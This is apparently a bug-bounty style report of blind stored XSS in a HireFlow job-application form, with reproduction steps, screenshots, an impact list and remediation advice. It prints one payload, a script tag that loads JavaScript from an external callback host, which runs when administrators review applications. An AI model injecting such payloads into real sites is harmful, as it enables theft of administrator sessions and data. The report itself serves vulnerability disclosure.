## Title
Blind Stored XSS in HireFlow Job Applications

## Description
**Affected URL:** https://hireflow.pwnedbox.site/

HireFlow's recruitment form accepts user-controlled content in First Name, Last Name, Phone, Current Location, Experience, Notice Period, and Cover Letter. Submitted applications are retained and displayed in the administrative dashboard. The supplied test description indicates that a callback originated from the administrative page, suggesting stored JavaScript execution in the review context. Independently verify this result before submission.

## Steps to Reproduce
1. Navigate to https://hireflow.pwnedbox.site/apply.php?job=1.
2. Use a harmless proof-of-execution marker in the applicant-controlled fields within the authorized lab.
3. Complete and submit the application.
4. Verify that the application confirmation page appears.
5. Using an authorized test account, review the submitted application in the administrative dashboard.
6. Confirm whether the stored content executes in the review context using non-sensitive test evidence.

**Administrative URL:** https://hireflow.pwnedbox.site/admin/index.php

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1: Payload Input in Applicant Information Fields**

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/85e966f1-f49c-4465-81ad-9856210f1798" />
<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/26c4a427-02fd-4d31-b0c7-a81e1c4064ec" />


**Screenshot 2: Successful Application Receipt**

<img width="959" height="501" alt="image" src="https://github.com/user-attachments/assets/02801097-7e28-4a1e-825a-0471253ff897" />

**Screenshot 3: Administrative Authentication Page**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/68e62023-4bcb-4ba6-bd8c-61ac4bc5cac4" />

**Screenshot 4: Stored Application in the Recruitment Dashboard**

<img width="959" height="500" alt="image" src="https://github.com/user-attachments/assets/4170c64e-7cce-4def-94fa-fe8528f5ad07" />

**Screenshot 5: Proof of Execution Associated with the Administrative Page**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/fba3bd8f-89cd-4767-8826-e307d1e18401" />

**Screenshot 6: Non-sensitive Browser Evidence Confirming Execution**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/9c540d1c-5a81-4140-9d85-96464321ded9" />

## Impact
- Unauthorized operations may be possible within the privileges of the affected administrator, depending on application safeguards.
- Stored JavaScript may execute in an authenticated administrative browser context.
- Information accessible to scripts on the affected page could potentially be exposed.

## Remediation
- Apply context-aware output encoding to all applicant-controlled values. For PHP HTML text contexts, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Treat application fields as plain text and use allowlist-based sanitization wherever rich HTML is explicitly supported.
- Avoid relying on blocked tag names or JavaScript function names as the primary XSS defense.
- Use a restrictive Content Security Policy and consider a WAF such as Cloudflare as additional protection, not as a replacement for secure rendering.
